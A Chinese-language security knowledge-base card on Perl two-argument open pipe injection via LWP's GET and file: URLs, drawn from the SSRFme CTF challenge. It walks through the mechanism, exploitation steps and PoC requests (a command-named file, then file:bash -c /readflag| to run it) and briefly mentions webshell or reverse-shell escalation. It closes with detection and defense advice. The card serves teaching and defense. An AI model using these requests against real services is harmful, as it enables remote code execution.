---
id: web-generic-perl-open-pipe-get-command-injection
title: 'Perl 两参数 open 管道注入：GET/open 文件名以 | 结尾被当命令执行，先造同名文件再 file: 读取回显'
type: scenario
domain: web
path: web/generic
technique: perl-two-arg-open-pipe-command-injection
tags:
- web
- perl
- rce
- command-injection
- open-pipe
- lwp
- filename
- file-protocol
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1099
  verified_at: '2026-12-13T01:20:53+08:00'
  notes: '已对照原文 SSRFme 与图13核对：shell_exec GET escapeshellarg、Perl 两参数 open 管道语义、先造同名文件再过 file: 读取回显、pathinfo 目录构造均一致；卡内 PoC 以 salt 泛化 mg5 盐值；未实测'
url: /docs/web/generic/web-generic-perl-open-pipe-get-command-injection/
draft: false
kb_aliases:
- Perl open 管道注入
- GET 函数命令执行
- 'file: 协议管道'
- 文件名管道执行
- LWP 文件名命令注入
- escapeshellarg 无防护
---

## 一句话结论

当 Web 应用把用户可控的文件名/URL 交给 Perl 的 GET（LWP::Simple）或两参数 `open` 读取时，文件名以 `|` 结尾会被 Perl 当成命令管道执行；由于 LWP 在 open 前会检查文件存在（`-e $path`），攻击者先在可写目录构造一个与“命令+竖线”同名的文件，再以 `file:<命令>|` 读取，命令输出即成为 GET 返回内容，被应用写入可访问文件后可回显读取。

## 原理

- Perl 的两参数 `open(F, $expr)` 有“魔法”语义：`$expr` 以 `|` 结尾表示以读管道方式执行前面的命令（`open(F, "cmd |")`），以 `|` 开头表示写管道；这是 Perl 的合法语法特性，不是 shell 解析。
- LWP::Simple 的 `GET` 对 `file:` URL 会取路径并先 `-e $path` 判断存在，随后 `open(F, $path)` 读取。若路径以 `|` 结尾且同名文件存在，就会执行命令并读取其标准输出，返回给调用者。
- 外层应用常用 `escapeshellarg()` 防命令注入——它把 `file:bash -c /readflag|` 变成一个完整的 shell 参数，shell 不会执行其中的管道；但 `escapeshellarg` 只影响 shell 解析层，阻止不了 Perl 内部 `open` 的管道语义，因此该防护被完全绕过。
- 同名文件是前置条件：`-e $path` 检查失败会返回 404，根本不走到 `open`。所以先调用一次“创建文件”的功能（如把空数据写入用户指定文件名），在目标工作目录生成名为 `命令|` 的文件（可借助路径穿越/文件名解析把命令写进子目录与文件名），再用 `file:` 读取触发。
- 为什么能回显：GET 把命令 stdout 作为文件内容返回，应用的 `file_put_contents` 再把它写到用户指定的输出文件，最终访问该文件即可读到命令结果（如 flag）。

## 触发条件

- 应用把用户可控文件名/URL 传给 Perl `GET`/`open`（如 `shell_exec("GET " . escapeshellarg($_GET['url']))`），且目标环境存在 libwww-perl。
- 存在“按用户指定文件名写文件/建目录”的能力，可构造与命令同名的文件（含空格与 `/` 时借助 dirname/basename 解析落到子目录）。
- 写入目录可被后续 `file:` 路径解析命中（同一工作目录）。
- 命令执行身份为 Web/PHP 进程用户，目标命令（如读 flag 的 readflag）可执行。

## 利用步骤

1. 审计源码定位 sink：`shell_exec("GET " . escapeshellarg($_GET['url']))`、`open(F,$path)` 等；确认 `file:` 协议与目录切换逻辑。
2. 先探测目录（如让 GET 读取 `/` 并把输出写入指定文件）确认工作目录与可写性。
3. 构造同名文件：`?url=&filename=bash -c /readflag|`，应用按 pathinfo 拆出目录 `bash -c ` 与文件名 `readflag|` 并写入空数据，形成“命令同名文件”。
4. 触发执行：`?url=file:bash -c /readflag|&filename=ll`，Perl 以读管道执行 `bash -c /readflag`，输出作为 GET 结果写入 `ll`。
5. 访问 `ll` 读取命令输出（flag）；如需要交互或多次执行，可把命令换成写 WebShell/反弹 Shell。

## PoC

```php
// 漏洞应用形态（节选）
$sandbox = "sandbox/" . md5("salt" . $_SERVER["REMOTE_ADDR"]);
@mkdir($sandbox); @chdir($sandbox);
$data = shell_exec("GET " . escapeshellarg($_GET["url"]));   // 调用 Perl GET
$info = pathinfo($_GET["filename"]);
$dir  = str_replace(".", "", basename($info["dirname"]));
@mkdir($dir); @chdir($dir);
@file_put_contents(basename($info["basename"]), $data);
```

```text
# 1) 构造与命令同名的文件（写入空内容）
GET /?url=&filename=bash -c /readflag|
#    -> 生成目录 "bash -c "，其中文件 "readflag|"

# 2) file: 读取触发 Perl open 管道，输出写入 ll
GET /?url=file:bash -c /readflag|&filename=ll

# 3) 访问 ll 读取命令输出
GET /sandbox/<md5>/ll
```

```perl
# Perl 侧语义示意
my $path = "bash -c /readflag|";
-e $path or die "not found";       # 必须先存在同名文件
open(my $fh, $path) or die $!;     # 结尾 | => 执行命令并读取 stdout
```

## 变体与关联

- 变体：写管道方向（`|cmd` 开头）可用于向命令 stdin 写数据；命令输出也可通过 GET 的错误信息/响应长度做盲侧信道。
- 变体：其它调用两参数 `open` 的 Perl CGI/脚本同样受影响（不只 LWP），凡用户可控路径进入 `open` 且未使用三参数形式即危险。
- 关联：`[[web-generic-command-injection-upload-filename-os-system]]` 等文件名注入卡（同类“文件名进入危险 API”，但 sink 为 shell）；`[[web-php-rce-get-meta-tags-meta-tag-function-call]]`（PHP GET 相关但不同机制）。
- 边界：Perl 使用三参数 `open`/LWP 新版本显式拒绝管道、应用未提供写文件能力导致同名文件无法构造、工作目录不可写、目标无 readflag/命令不可执行时链不成立。

## 检测与防御

- 检测：请求参数中出现以 `|` 结尾的文件名、`file:` 前缀 URL；Web 目录出现大量名字含空格/命令片段的文件；GET 子进程异常。
- 防御：Perl 一律使用三参数 `open(my $fh, '<', $path)`；避免把用户输入传给 LWP `GET`/`open`；对文件名做白名单与路径规范化；Web 进程最小权限，禁用不必要的 `shell_exec` 调用。
